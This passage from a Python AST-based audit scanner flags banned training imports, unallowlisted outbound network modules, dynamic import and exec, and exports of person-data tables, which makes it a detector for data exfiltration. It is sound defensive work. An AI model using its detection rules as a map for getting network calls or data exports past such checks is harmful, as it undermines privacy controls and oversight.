    for pref in BANNED_PY_DEP_PREFIXES:
        if root.startswith(pref):
            return root
    return None


def _is_truthy_store_value(node: ast.AST | None, env: dict[str, set[str]]) -> bool:
    """True unless `store` is explicitly False or None (fail closed)."""
    if node is None:
        return True
    if isinstance(node, ast.Constant):
        if node.value is False or node.value is None or node.value == 0:
            return False
        if isinstance(node.value, str) and node.value.strip().lower() in ("false", "0", "no", "off", ""):
            return False
        return True
    resolved = _resolve_strings(node, env)
    if resolved and all(r.strip().lower() in ("false", "0", "no", "off", "") for r in resolved):
        return False
    return True


def _network_module_of(module_name: str, imported_names: list[str] | None = None) -> str | None:
    """Return canonical outbound network module name if imported, else None."""
    mod = module_name.strip()
    if mod == "urllib.request":
        if imported_names is not None and all(n in PURE_URLLIB_HELPERS for n in imported_names):
            return None
        return "urllib.request"
    if mod == "urllib" and imported_names is not None:
        if "request" in imported_names:
            return "urllib.request"
        return None
    if mod == "http" and imported_names is not None:
        if "client" in imported_names:
            return "http.client"
        return None
    if mod == "multiprocessing" and imported_names is not None:
        if "connection" in imported_names:
            return "multiprocessing.connection"
        return None
    for net in OUTBOUND_NETWORK_MODULES:
        if mod == net or mod.startswith(net + "."):
            return net
    return None


def _shell_tokens_from_expr(expr: ast.AST | None, env: dict[str, set[str]]) -> list[str]:
    """Extract all command tokens from a subprocess/os shell argument."""
    raw_strings: list[str] = []
    if expr is None:
        return []
    if isinstance(expr, (ast.List, ast.Tuple)):
        for elt in expr.elts:
            raw_strings.extend(sorted(_resolve_strings(elt, env)))
    else:
        raw_strings.extend(sorted(_resolve_strings(expr, env)))
    tokens: list[str] = []
    for s in raw_strings:
        for piece in re.split(r"[\s;&|`$()<>'\"]+", s):
            if piece:
                tokens.append(piece)
    return tokens


def _is_write_open_mode(node: ast.Call, env: dict[str, set[str]], *, mode_pos_index: int = 1) -> bool:
    """True when an open/archive call uses a write/append/create mode.

    * Builtin `open(file, mode)` / `io.open(file, mode)` / `gzip.open(file, mode)` /
      `io.FileIO(file, mode)` / `zipfile.ZipFile(file, mode)`: `mode_pos_index = 1`.
    * `Path.open(mode, ...)`: `mode_pos_index = 0`.
    """
    if any(kw.arg is None for kw in node.keywords) or any(isinstance(a, ast.Starred) for a in node.args):
        return True  # `**kwargs` / `*args` unpacking fails closed.
    mode_node: ast.AST | None = None
    if len(node.args) > mode_pos_index:
        mode_node = node.args[mode_pos_index]
    for kw in node.keywords:
        if kw.arg == "mode":
            mode_node = kw.value
    if mode_node is None:
        return False
    modes = _resolve_strings(mode_node, env)
    if not modes:
        return True  # Dynamic/unresolvable mode fails closed.
    return any(any(ch in m for ch in ("w", "a", "x", "+")) for m in modes)


def _enclosing_func_map(tree: ast.AST) -> dict[int, ast.FunctionDef | ast.AsyncFunctionDef | None]:
    """Map every AST node id to its innermost enclosing function def (or None)."""
    mapping: dict[int, ast.FunctionDef | ast.AsyncFunctionDef | None] = {}

    def _visit(node: ast.AST, current_fn: ast.FunctionDef | ast.AsyncFunctionDef | None) -> None:
        mapping[id(node)] = current_fn
        nxt = node if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) else current_fn
        for child in ast.iter_child_nodes(node):
            _visit(child, nxt)

    _visit(tree, None)
    return mapping


def _is_audited_worker_ca_pin_write(
    relpath: str,
    node: ast.Call,
    enclosing_fn: ast.FunctionDef | ast.AsyncFunctionDef | None,
    env: dict[str, set[str]],
) -> bool:
    """Closed AST-shape allowlist for `packages/spine/worker.py`'s TSA `pin.crt` write.

    Permits `open(pinned, "wb")` ONLY inside `_checkpoint_over` or `sign`, when:
      * `pinned` is NOT a parameter and has ZERO `NamedExpr`/`For`/`AsyncFor`/
        `comprehension`/`With`/`ExceptHandler`/`AnnAssign` bindings anywhere in
        the enclosing function,
      * `pinned` is assigned EXACTLY ONCE via `pinned = os.path.join(<var>, "pin.crt")`
        where `<var>` is bound by `with tempfile.TemporaryDirectory() as <var>:`,
      * ZERO resolved string expressions inside `enclosing_fn` reference any
        `PERSON_DATA_TABLES`, and
      * every `cur.execute(...)` inside `enclosing_fn` uses a static SQL string
        referencing ZERO `PERSON_DATA_TABLES`.
    """
    if relpath != "packages/spine/worker.py" or enclosing_fn is None:
        return False
    if enclosing_fn.name not in ("_checkpoint_over", "sign"):
        return False
    if not node.args or not isinstance(node.args[0], ast.Name) or node.args[0].id != "pinned":
        return False

    param_names = {
        a.arg for a in (
            enclosing_fn.args.posonlyargs
            + enclosing_fn.args.args
            + enclosing_fn.args.kwonlyargs
        )
    }
    if enclosing_fn.args.vararg:
        param_names.add(enclosing_fn.args.vararg.arg)
    if enclosing_fn.args.kwarg:
        param_names.add(enclosing_fn.args.kwarg.arg)
    if "pinned" in param_names:
        return False

    def _binds_name(target: ast.AST | None, name: str) -> bool:
        if target is None:
            return False
        return any(isinstance(n, ast.Name) and n.id == name for n in ast.walk(target))

    tempdir_withs: list[tuple[ast.With | ast.AsyncWith, str]] = []
    pin_assigns: list[tuple[ast.Assign, str]] = []
    for n in ast.walk(enclosing_fn):
        # Forbid ANY non-Assign binding of `pinned` (`:=`, `for`, `with as`, `except as`, `AnnAssign`)
        if isinstance(n, ast.NamedExpr) and _binds_name(n.target, "pinned"):
            return False
        if isinstance(n, (ast.For, ast.AsyncFor)) and _binds_name(n.target, "pinned"):
            return False
        if isinstance(n, ast.comprehension) and _binds_name(n.target, "pinned"):
            return False
        if isinstance(n, ast.ExceptHandler) and n.name == "pinned":
            return False
        if isinstance(n, ast.AnnAssign) and _binds_name(n.target, "pinned"):
            return False
        if isinstance(n, (ast.With, ast.AsyncWith)):
            for item in n.items:
                if _binds_name(item.optional_vars, "pinned"):
                    return False
                if (isinstance(item.context_expr, ast.Call)
                        and _dotted_name(item.context_expr.func) == "tempfile.TemporaryDirectory"
                        and isinstance(item.optional_vars, ast.Name)):
                    tempdir_withs.append((n, item.optional_vars.id))
        if isinstance(n, ast.Assign):
            for t in n.targets:
                if _binds_name(t, "pinned"):
                    if isinstance(t, ast.Name) and t.id == "pinned":
                        pin_assigns.append((n, ast.unparse(n.value)))
                    else:
                        return False
        # Check every resolved string inside `enclosing_fn` for person-data tables
        if isinstance(n, (ast.Constant, ast.BinOp, ast.JoinedStr, ast.Name)):
            for s in _resolve_strings(n, env):
                low = s.lower()
                if any(tbl in low for tbl in PERSON_DATA_TABLES):
                    return False
        # Require every SQL execute inside `enclosing_fn` to be a static SQL string
        if isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute) and n.func.attr == "execute":
            if not n.args or not _resolve_strings(n.args[0], env):
                return False

    if len(pin_assigns) != 1:
        return False
    pin_assign_node, pin_expr = pin_assigns[0]
    m = re.fullmatch(r"""os\.path\.join\((\w+),\s*['"]pin\.crt['"]\)""", pin_expr)
    if m is None:
        return False
    td_var = m.group(1)
    if td_var in param_names:
        return False
    # Forbid ANY Assign/AnnAssign/NamedExpr/loop/except rebinding of `td_var` inside `enclosing_fn`.
    for n in ast.walk(enclosing_fn):
        if isinstance(n, ast.Assign) and any(_binds_name(t, td_var) for t in n.targets):
            return False
        if isinstance(n, ast.AnnAssign) and _binds_name(n.target, td_var):
            return False
        if isinstance(n, ast.AugAssign) and (_binds_name(n.target, td_var) or _binds_name(n.target, "pinned")):
            return False
        if isinstance(n, ast.NamedExpr) and _binds_name(n.target, td_var):
            return False
        if isinstance(n, (ast.For, ast.AsyncFor, ast.comprehension)) and _binds_name(n.target, td_var):
            return False
        if isinstance(n, ast.ExceptHandler) and n.name == td_var:
            return False
    # Require BOTH `pin_assign_node` AND `open(pinned, "wb")` (`node`) to be strict descendants
    # inside the same `with tempfile.TemporaryDirectory() as <td_var>:` body!
    for with_node, wvar in tempdir_withs:
        if wvar != td_var:
            continue
        body_ids = {id(desc) for stmt in with_node.body for desc in ast.walk(stmt)}
        if id(pin_assign_node) in body_ids and id(node) in body_ids:
            return True
    return False


def _walk_rhs_values(node: ast.AST) -> list[ast.AST]:
    """Flatten tuple/list literals on an assignment RHS for rebinding checks."""
    if isinstance(node, (ast.Tuple, ast.List)):
        out: list[ast.AST] = []
        for e in node.elts:
            out.extend(_walk_rhs_values(e))
        return out
    return [node]


def _check_sensitive_symbol(
    sym: str,
    relpath: str,
    lineno: int,
    how: str,
    *,
    enforce_model_call_seams: bool,
    findings: list[str],
) -> None:
    s_low = sym.lower()
    s_tokens = set(_split_identifier_tokens(sym))
    if s_low in BANNED_FULL_IDENTIFIERS or (s_tokens & BANNED_IDENTIFIER_TOKENS):
        findings.append(f"{relpath}:{lineno}: {how} for banned training symbol `{sym}`")
    if sym in DYNAMIC_IMPORT_ATTRS or sym in BANNED_DYNAMIC_EXEC_CALLS:
        findings.append(f"{relpath}:{lineno}: {how} for dynamic-import/exec symbol `{sym}`")
    if sym in BANNED_RUNTIME_INTROSPECTION_ATTRS:
        findings.append(f"{relpath}:{lineno}: {how} for runtime introspection/file-handler symbol `{sym}`")
    if enforce_model_call_seams:
        if sym == "stream_call" and relpath not in ALLOWED_STREAM_CALL_MODULES:
            findings.append(f"{relpath}:{lineno}: {how} for `stream_call` outside allowlist")
        if sym in ("make_anthropic_call", "make_openai_compat_call") and relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
            findings.append(f"{relpath}:{lineno}: {how} for `{sym}` outside allowlist")
        if sym in ("_fetch", "_OPENER") and relpath != "packages/spine/api/oidc.py":
            findings.append(f"{relpath}:{lineno}: {how} for private OIDC transport `{sym}`")
        if sym == "stamp" and relpath not in ALLOWED_TSA_MODULES:
            findings.append(f"{relpath}:{lineno}: {how} for TSA transport `{sym}`")


def _check_json_payload_object(
    obj: object,
    relpath: str,
    lineno: int,
    findings: list[str],
) -> None:
    """Recursively audit a statically parsed JSON object for training/storage flags."""
    for jpath, k, v in _walk_json_keys(obj):
        k_low = k.strip().lower()
        if k_low == "store" and v not in (False, None, 0, "false", "0", "no", "off", ""):
            findings.append(
                f"{relpath}:{lineno}: opt-in provider storage in JSON payload at `{jpath}`")
        elif k_low in BANNED_TRAINING_KEYS:
            findings.append(
                f"{relpath}:{lineno}: banned training/retention key `{k}` in JSON payload")
        elif k_low in BANNED_TRAINING_HEADERS:
            findings.append(
                f"{relpath}:{lineno}: banned training/retention header `{k}` in JSON payload")
        elif k_low == "purpose" and isinstance(v, str) and v.strip().lower() in BANNED_PURPOSE_VALUES:
            findings.append(
                f"{relpath}:{lineno}: training upload `purpose={v!r}` in JSON payload")


def scan_python_source(
    source: str,
    relpath: str,
    *,
    allowed_top_level: frozenset[str] | None = None,
    allowed_sensitive: dict[str, frozenset[str]] | None = None,
    allowed_outbound: dict[str, frozenset[str]] | None = None,
    check_dataset_exports: bool = True,
    enforce_model_call_seams: bool = True,
    fail_on_unresolvable_dynamic_import: bool = True,
    forbid_test_imports: bool = False,
    allowed_spec_from_file: dict[str, frozenset[str]] | None = None,
    allowed_dataset_literals: dict[str, frozenset[str]] | None = None,
) -> list[str]:
    """Scan one Python module via AST for Invariants A, B, and D.

    Returns a sorted list of violation strings (`[]` when clean).
    """
    findings: list[str] = []
    try:
        tree = ast.parse(source, filename=relpath)
    except SyntaxError as exc:
        return [f"{relpath}:{exc.lineno}: syntax error prevents audit ({exc.msg})"]

    # P1-1: if code accesses `.__doc__`, do NOT exempt docstrings from string scanning!
    reads_doc_attr = any(
        isinstance(n, ast.Attribute) and n.attr == "__doc__" for n in ast.walk(tree)
    )
    doc_ids = set() if reads_doc_attr else _docstring_nodes(tree)
    env = _collect_string_env(tree)
    enclosing_fns = _enclosing_func_map(tree)

    importlib_aliases: set[str] = {"importlib"}
    importlib_util_aliases: set[str] = set()
    import_module_aliases: set[str] = set()
    spec_from_file_aliases: set[str] = set()
    builtins_aliases: set[str] = {"builtins", "__builtins__"}
    builtin_import_aliases: set[str] = {"__import__"}
    getattr_aliases: set[str] = {"getattr"}
    setattr_aliases: set[str] = {"setattr"}
    operator_aliases: set[str] = set()
    operator_getter_aliases: set[str] = set()
    partial_aliases: set[str] = set()
    functools_aliases: set[str] = {"functools"}
    sys_aliases: set[str] = {"sys"}
    csv_aliases: set[str] = set()
    subprocess_aliases: set[str] = set()
    os_aliases: set[str] = set()
    os_exec_aliases: set[str] = set()
    os_write_aliases: set[str] = set()
    shutil_aliases: set[str] = set()
    shutil_write_aliases: set[str] = set()
    urllib_aliases: set[str] = {"urllib"}
    http_aliases: set[str] = {"http"}
    io_aliases: set[str] = set()
    io_open_aliases: set[str] = set()
    fileio_aliases: set[str] = set()
    gzip_aliases: set[str] = {"gzip", "bz2", "lzma", "codecs"}
    tempfile_aliases: set[str] = set()
    named_tmp_aliases: set[str] = set()
    zipfile_aliases: set[str] = set()
    zipfile_cls_aliases: set[str] = set()
    tarfile_aliases: set[str] = set()
    sqlite3_aliases: set[str] = set()
    oidc_aliases: set[str] = set()
    tsa_aliases: set[str] = set()
    network_imports_found: set[str] = set()
    person_tables_referenced: set[str] = set()
    allowed_specs_here = (allowed_spec_from_file or {}).get(relpath, frozenset())
    allowed_lits_here = (allowed_dataset_literals or {}).get(relpath, frozenset())

    # Pass 1: closed positive import allowlist + person-data table references across ALL resolved strings.
    def _check_positive_import(top: str, full: str, lineno: int) -> None:
        if allowed_top_level is None:
            return
        if top in allowed_top_level:
            return
        sens_files = (allowed_sensitive or {}).get(top)
        if sens_files is not None and relpath in sens_files:
            return
        findings.append(
            f"{relpath}:{lineno}: unallowlisted top-level import `{full}` "
            f"(not in closed positive allowlist for this module)")

    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                mod = alias.name
                top = mod.split(".", 1)[0]
                _check_positive_import(top, mod, node.lineno)
                if mod in BANNED_PACKAGE_PARENT_IMPORTS:
                    findings.append(
                        f"{relpath}:{node.lineno}: bare package-parent import `{mod}` forbidden (import leaf module directly)")
                asname = alias.asname or top
                if mod == "importlib":
                    importlib_aliases.add(asname)
                elif mod == "importlib.util":
                    importlib_util_aliases.add(alias.asname or "importlib.util")
                elif mod in BANNED_DYNAMIC_LOAD_MODULES or any(
                    mod.startswith(b + ".") for b in BANNED_DYNAMIC_LOAD_MODULES
                ):
                    findings.append(
                        f"{relpath}:{node.lineno}: banned dynamic-loader import `{mod}`")
                if mod == "builtins":
                    builtins_aliases.add(asname)
                if mod == "operator":
                    operator_aliases.add(asname)
                if mod == "functools":
                    functools_aliases.add(asname)
                if mod == "sys":
                    sys_aliases.add(asname)
                if mod == "csv":
                    csv_aliases.add(asname)
                if mod == "subprocess":
                    subprocess_aliases.add(asname)
                if mod == "os":
                    os_aliases.add(asname)
                if mod == "shutil":
                    shutil_aliases.add(asname)
                if mod == "urllib":
                    urllib_aliases.add(asname)
                if mod == "http":
                    http_aliases.add(asname)
                if mod == "io":
                    io_aliases.add(asname)
                if mod in ("gzip", "bz2", "lzma", "codecs"):
                    gzip_aliases.add(asname)
                if mod == "tempfile":
                    tempfile_aliases.add(asname)
                if mod == "zipfile":
                    zipfile_aliases.add(asname)
                if mod == "tarfile":
                    tarfile_aliases.add(asname)
                if mod == "sqlite3":
                    sqlite3_aliases.add(asname)
                if forbid_test_imports and (mod == "packages.spine.tests" or mod.startswith("packages.spine.tests.")):
                    findings.append(
                        f"{relpath}:{node.lineno}: production module imports test package `{mod}`")
                if enforce_model_call_seams:
                    if mod == "packages.spine.api.oidc":
                        oidc_aliases.add(alias.asname or "packages.spine.api.oidc")
                        if relpath not in ALLOWED_OIDC_MODULES:
                            findings.append(
                                f"{relpath}:{node.lineno}: unallowlisted import of `packages.spine.api.oidc`")
                    if mod == "packages.spine.proof.tsa":
                        tsa_aliases.add(alias.asname or "packages.spine.proof.tsa")
                        if relpath not in ALLOWED_TSA_MODULES:
                            findings.append(
                                f"{relpath}:{node.lineno}: unallowlisted import of `packages.spine.proof.tsa`")
                banned = _is_banned_library(mod)
                if banned is not None:
                    findings.append(
                        f"{relpath}:{node.lineno}: banned ML/training/telemetry import `{mod}` ({banned})")
                net = _network_module_of(mod)
                if net is not None:
                    network_imports_found.add(net)

        elif isinstance(node, ast.ImportFrom):
            resolved_mod = _resolve_relative_module(relpath, node.module, node.level)
            names = [a.name for a in node.names]
            if node.level == 0 and resolved_mod:
                _check_positive_import(resolved_mod.split(".", 1)[0], resolved_mod, node.lineno)
            if resolved_mod == "packages.spine":
                for a in node.names:
                    if f"packages.spine.{a.name}" in BANNED_PACKAGE_PARENT_IMPORTS:
                        findings.append(
                            f"{relpath}:{node.lineno}: bare package-parent import `from packages.spine import {a.name}` forbidden")
            if forbid_test_imports and "*" in names:
                findings.append(
                    f"{relpath}:{node.lineno}: wildcard import `from {resolved_mod} import *` fails closed in `packages/`")
            if resolved_mod in BANNED_PACKAGE_PARENT_IMPORTS and "*" in names:
                findings.append(
                    f"{relpath}:{node.lineno}: wildcard import from `{resolved_mod}` forbidden")
            if "*" in names and resolved_mod in BANNED_WILDCARD_IMPORT_MODULES:
                findings.append(
                    f"{relpath}:{node.lineno}: wildcard import `from {resolved_mod} import *` fails closed")
            if forbid_test_imports and (
                resolved_mod == "packages.spine.tests"
                or resolved_mod.startswith("packages.spine.tests.")
                or (resolved_mod == "packages.spine" and "tests" in names)
            ):
                findings.append(
                    f"{relpath}:{node.lineno}: production module imports test package from `{resolved_mod}`")
            if resolved_mod == "importlib":
                for a in node.names:
                    if a.name in ("import_module", "reload"):
                        import_module_aliases.add(a.asname or a.name)
                    elif a.name == "util":
                        importlib_util_aliases.add(a.asname or "util")
                    elif a.name == "machinery":
                        findings.append(
                            f"{relpath}:{node.lineno}: banned dynamic-loader import `from importlib import machinery`")
            elif resolved_mod == "importlib.util":
                for a in node.names:
                    if a.name == "find_spec":
                        import_module_aliases.add(a.asname or a.name)
                    elif a.name == "spec_from_file_location":
                        spec_from_file_aliases.add(a.asname or a.name)
            elif resolved_mod in BANNED_DYNAMIC_LOAD_MODULES or any(
                resolved_mod.startswith(b + ".") for b in BANNED_DYNAMIC_LOAD_MODULES
            ):
                findings.append(
                    f"{relpath}:{node.lineno}: banned dynamic-loader import `from {resolved_mod} import ...`")
            if resolved_mod == "builtins":
                for a in node.names:
                    if a.name == "__import__":
                        builtin_import_aliases.add(a.asname or a.name)
                    elif a.name == "getattr":
                        getattr_aliases.add(a.asname or a.name)
                    elif a.name == "setattr":
                        setattr_aliases.add(a.asname or a.name)
                    elif a.name in BANNED_DYNAMIC_EXEC_CALLS:
                        findings.append(
                            f"{relpath}:{node.lineno}: banned dynamic execution import `from builtins import {a.name}`")
            if resolved_mod == "operator":
                for a in node.names:
                    if a.name in ("attrgetter", "methodcaller"):
                        operator_getter_aliases.add(a.asname or a.name)
            if resolved_mod == "functools":
                for a in node.names:
                    if a.name == "partial":
                        partial_aliases.add(a.asname or a.name)
            if resolved_mod == "os":
                for a in node.names:
                    if a.name in OS_EXEC_FUNCS:
                        os_exec_aliases.add(a.asname or a.name)
                    if a.name in ("open", "fdopen", "write"):
                        os_write_aliases.add(a.asname or a.name)
            if resolved_mod == "shutil":
                for a in node.names:
                    if a.name in ("copy", "copy2", "copyfile", "copyfileobj", "move"):
                        shutil_write_aliases.add(a.asname or a.name)
            if resolved_mod in ("io", "codecs", "gzip", "bz2", "lzma"):
                for a in node.names:
                    if a.name == "open":
                        io_open_aliases.add(a.asname or a.name)
                    elif resolved_mod == "io" and a.name == "FileIO":
                        fileio_aliases.add(a.asname or a.name)
            if resolved_mod == "tempfile":
                for a in node.names:
                    if a.name in ("NamedTemporaryFile", "SpooledTemporaryFile", "mkstemp"):
                        named_tmp_aliases.add(a.asname or a.name)
            if resolved_mod == "zipfile":
                for a in node.names:
                    if a.name == "ZipFile":
                        zipfile_cls_aliases.add(a.asname or a.name)
            if resolved_mod == "csv":
                for a in node.names:
                    if a.name.lower() in ("writer", "dictwriter"):
                        findings.append(
                            f"{relpath}:{node.lineno}: dataset CSV writer import `from csv import {a.name}`")
            if resolved_mod == "subprocess":
                for a in node.names:
                    subprocess_aliases.add(a.asname or a.name)
            if resolved_mod in ("asyncio", "anyio"):
                for a in node.names:
                    if a.name in BANNED_ASYNCIO_NET_ATTRS:
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted {resolved_mod} network import `{a.name}`")
            if resolved_mod == "logging.handlers":
                for a in node.names:
                    if a.name in BANNED_LOGGING_NET_HANDLERS or a.name == "*":
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted network logging handler import `{a.name}`")
            if enforce_model_call_seams:
                if resolved_mod == "packages.spine.understand" and "client" in names:
                    if relpath not in (ALLOWED_STREAM_CALL_MODULES | {"evals/tranche/grade_private_twin.py"}):
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted module import `from packages.spine.understand import client`")
                if resolved_mod == "packages.spine.understand" and "provider" in names:
                    if relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted module import `from packages.spine.understand import provider`")
                if resolved_mod == "packages.spine.understand.client" and ("stream_call" in names or "*" in names):
                    if relpath not in ALLOWED_STREAM_CALL_MODULES:
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted import of `understand.client` (`{names}`)")
                if resolved_mod == "packages.spine.understand.provider":
                    if "*" in names and relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted wildcard import of `understand.provider`")
                    for fn in ("make_anthropic_call", "make_openai_compat_call"):
                        if fn in names and relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
                            findings.append(
                                f"{relpath}:{node.lineno}: unallowlisted import of provider factory `{fn}`")
                if resolved_mod == "packages.spine.api.oidc" or (
                    resolved_mod == "packages.spine.api" and "oidc" in names
                ):
                    if relpath not in ALLOWED_OIDC_MODULES:
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted import of `packages.spine.api.oidc`")
                    else:
                        for a in node.names:
                            if a.name == "oidc":
                                oidc_aliases.add(a.asname or a.name)
                            elif a.name in ("_fetch", "_OPENER") and relpath != "packages/spine/api/oidc.py":
                                findings.append(
                                    f"{relpath}:{node.lineno}: unallowlisted import of private OIDC `{a.name}`")
                if resolved_mod == "packages.spine.proof.tsa" or (
                    resolved_mod == "packages.spine.proof" and "tsa" in names
                ):
                    if relpath not in ALLOWED_TSA_MODULES:
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted import of `packages.spine.proof.tsa`")

            banned = _is_banned_library(resolved_mod)
            if banned is not None:
                findings.append(
                    f"{relpath}:{node.lineno}: banned ML/training/telemetry import `from {resolved_mod} import ...` ({banned})")
            else:
                for a in node.names:
                    sub = f"{resolved_mod}.{a.name}" if resolved_mod else a.name
                    sub_banned = _is_banned_library(sub)
                    if sub_banned is not None:
                        findings.append(
                            f"{relpath}:{node.lineno}: banned ML/training/telemetry import `{sub}` ({sub_banned})")
            net = _network_module_of(resolved_mod, names)
            if net is not None:
                network_imports_found.add(net)

        elif isinstance(node, (ast.Constant, ast.BinOp, ast.JoinedStr, ast.Call, ast.Name)):
            if isinstance(node, ast.Constant) and id(node) in doc_ids:
                continue
            if isinstance(node, ast.Name) and node.id not in env:
                continue
            if isinstance(node, ast.BinOp) and not isinstance(node.op, (ast.Add, ast.Mod)):
                continue
            if isinstance(node, ast.Call) and not (
                isinstance(node.func, ast.Attribute) and node.func.attr in ("join", "format", "replace")
            ):
                continue
            for resolved in _resolve_strings(node, env):
                low = resolved.lower()
                for tbl in PERSON_DATA_TABLES:
                    if tbl in low:
                        person_tables_referenced.add(tbl)

    if allowed_outbound is not None:
        permitted = allowed_outbound.get(relpath, frozenset())
        for net in sorted(network_imports_found - permitted):
            findings.append(
                f"{relpath}: unallowlisted outbound network import `{net}` "
                f"(allowed here: {sorted(permitted) if permitted else 'NONE'})")

    # Track allowed `spec_from_file_location` calls in `evals/`.
    allowed_spec_attr_ids: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            callee = _dotted_name(node.func) or ""
            is_spec_call = (
                callee in spec_from_file_aliases
                or callee == "importlib.util.spec_from_file_location"
                or any(callee == f"{a}.spec_from_file_location" for a in importlib_util_aliases)
                or any(callee == f"{a}.util.spec_from_file_location" for a in importlib_aliases)
            )
            if is_spec_call and allowed_specs_here:
                arg0 = node.args[0] if node.args else next(
                    (kw.value for kw in node.keywords if kw.arg == "name"), None
                )
                names0 = _resolve_strings(arg0, env)
                if names0 and names0 <= allowed_specs_here:
                    allowed_spec_attr_ids.add(id(node.func))
                    allowed_spec_attr_ids.add(id(node))

    # Pass 2: walk every executable node.
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            low_name = node.name.lower()
            tokens = set(_split_identifier_tokens(node.name))
            if low_name in BANNED_FULL_IDENTIFIERS or (tokens & BANNED_IDENTIFIER_TOKENS):
                findings.append(
                    f"{relpath}:{node.lineno}: training/fine-tuning symbol definition `{node.name}`")

        # 2b. Attribute chains
        if isinstance(node, ast.Attribute):
            chain = _dotted_name(node)
            attr = node.attr
            attr_low = attr.lower()
            if enforce_model_call_seams:
                if attr == "stream_call" and relpath not in ALLOWED_STREAM_CALL_MODULES:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted attribute reference to `stream_call` (`{chain}`)")
                if attr in ("make_anthropic_call", "make_openai_compat_call") and relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted attribute reference to `{attr}` (`{chain}`)")
                if attr in ("_fetch", "_OPENER") and relpath != "packages/spine/api/oidc.py":
                    if chain and any(chain.startswith(f"{a}.") for a in oidc_aliases | {"oidc"}):
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted private OIDC reference `{chain}`")
                if attr == "oidc" and relpath not in ALLOWED_OIDC_MODULES:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted transitive `.oidc` attribute access (`{chain}`)")
                if attr == "tsa" and relpath not in ALLOWED_TSA_MODULES:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted transitive `.tsa` attribute access (`{chain}`)")
                if attr == "stamp" and relpath not in ALLOWED_TSA_MODULES:
                    if chain and any(chain.startswith(f"{a}.") for a in tsa_aliases | {"tsa"}):
                        findings.append(
                            f"{relpath}:{node.lineno}: unallowlisted TSA stamp reference `{chain}`")
            if attr in DYNAMIC_IMPORT_ATTRS and id(node) not in allowed_spec_attr_ids:
                if attr in ("spec_from_file_location", "resolve_name", "run_module", "run_path"):
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted dynamic-loader attribute `{chain or attr}`")
            if attr in BANNED_ASYNCIO_NET_ATTRS and allowed_outbound is not None:
                permitted = allowed_outbound.get(relpath, frozenset())
                if "socket" not in permitted:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted network/subprocess attribute `{chain or attr}`")
            if attr in BANNED_LOGGING_NET_HANDLERS and allowed_outbound is not None:
                findings.append(
                    f"{relpath}:{node.lineno}: unallowlisted network logging handler `{chain or attr}`")
            if attr in BANNED_RUNTIME_INTROSPECTION_ATTRS:
                findings.append(
                    f"{relpath}:{node.lineno}: forbidden runtime introspection/file-handler attribute `{chain or attr}`")
            if chain:
                low_chain = chain.lower()
                for banned_chain in BANNED_ATTR_CHAINS:
                    if low_chain == banned_chain or low_chain.endswith("." + banned_chain):
                        findings.append(
                            f"{relpath}:{node.lineno}: banned training/dataset attribute chain `{chain}`")
                attr_tokens = set(_split_identifier_tokens(attr))
                if attr_low in BANNED_FULL_IDENTIFIERS or (attr_tokens & BANNED_IDENTIFIER_TOKENS):
                    findings.append(
                        f"{relpath}:{node.lineno}: banned training/fine-tuning attribute `{chain}`")
                if check_dataset_exports:
                    parts = chain.split(".")
                    if len(parts) == 2 and parts[0] in csv_aliases and parts[1].lower() in ("writer", "dictwriter"):
                        tbl_note = (f" alongside person-data tables {sorted(person_tables_referenced)}"
                                    if person_tables_referenced else "")
                        findings.append(
                            f"{relpath}:{node.lineno}: dataset CSV writer `{chain}`{tbl_note}")
                if allowed_outbound is not None:
                    permitted = allowed_outbound.get(relpath, frozenset())
                    parts_c = chain.split(".")
                    for idx in range(len(parts_c) - 1):
                        p0, p1 = parts_c[idx], parts_c[idx + 1]
                        if (p0 == "urllib" or (idx == 0 and p0 in urllib_aliases)) and p1 == "request":
                            if "urllib.request" not in permitted and parts_c[-1] not in PURE_URLLIB_HELPERS:
                                findings.append(
                                    f"{relpath}:{node.lineno}: unallowlisted outbound HTTP attribute `{chain}`")
                        if (p0 == "http" or (idx == 0 and p0 in http_aliases)) and p1 == "client":
                            if "http.client" not in permitted:
                                findings.append(
                                    f"{relpath}:{node.lineno}: unallowlisted outbound HTTP attribute `{chain}`")

        # 2c. Rebinding checks across Assign, AnnAssign, and NamedExpr (walrus),
        #     including tuple/list unpacking (`a, b = importlib.import_module, 1`).
        if isinstance(node, (ast.Assign, ast.AnnAssign, ast.NamedExpr)):
            val_expr = node.value
            if val_expr is not None:
                for item in _walk_rhs_values(val_expr):
                    rhs_chain = _dotted_name(item) or ""
                    rhs_leaf = rhs_chain.split(".")[-1] if rhs_chain else ""
                    if rhs_leaf in DYNAMIC_IMPORT_ATTRS or rhs_leaf in BANNED_DYNAMIC_EXEC_CALLS:
                        findings.append(
                            f"{relpath}:{node.lineno}: rebinding dynamic-import/exec symbol `{rhs_chain}` fails closed")
                    if enforce_model_call_seams:
                        if rhs_leaf == "stream_call" and relpath not in ALLOWED_STREAM_CALL_MODULES:
                            findings.append(
                                f"{relpath}:{node.lineno}: rebinding `stream_call` outside allowlisted modules")
                        if rhs_leaf in ("make_anthropic_call", "make_openai_compat_call") and relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
                            findings.append(
